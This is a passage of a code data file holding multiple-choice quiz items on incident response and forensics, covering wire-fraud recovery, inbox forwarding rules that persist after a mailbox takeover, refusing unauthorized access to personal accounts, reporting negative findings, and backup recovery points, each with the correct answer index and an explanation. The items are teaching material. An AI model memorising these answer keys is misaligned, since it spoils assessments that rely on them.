    why: "Recovering money depends on speed. The bank and the FBI's IC3 can sometimes freeze a wire if told within hours or days. The mailbox can be examined after.",
  },
  {
    ask: "After a mailbox takeover, the password was reset and all sessions signed out, yet the attacker still sees new mail. What is the most likely cause?",
    replies: ["The new password was too short", "The mail server is slow", "An inbox rule still forwards mail to an outside address", "Password changes take a day to apply"],
    right: 2,
    why: "Inbox rules and forwarding run on the server whatever the password is. Remove them, and review third-party app consents, which can also keep access.",
  },
  {
    ask: "HR asks a company examiner to sign in to a former employee's personal email account to look for company files. What should the examiner do?",
    replies: ["Sign in if HR provides the password", "Sign in, but only read the sent folder", "Search the account from the company laptop's saved session", "Decline and refer it to legal; personal accounts need consent or a court order"],
    right: 3,
    why: "Entering someone else's account without authorization can be a crime and would taint the case. Personal devices and accounts are a matter for the lawyers.",
  },
  {
    ask: "A forensic report on a laptop says what was found. Why should it also say what the examiner looked for and did NOT find?",
    replies: ["It shows how wide the search was and keeps the report fair", "Courts require reports to be long", "It hides the important findings", "It proves the suspect's motive"],
    right: 0,
    why: "A report that lists only what supports one side looks biased. Naming the searches that found nothing lets a reader weigh the evidence fairly.",
  },
  {
    ask: "Your backup runs once a day at midnight. Your laptop dies at 11 p.m. What is the most work you could lose?",
    replies: ["About 1 hour", "About 23 hours: everything since midnight", "Nothing, since a backup exists", "A full week"],
    right: 1,
    why: "Everything since the last backup is at risk: midnight to 11 p.m. is 23 hours. That gap is the recovery point, and more frequent backups shrink it.",
  },
];
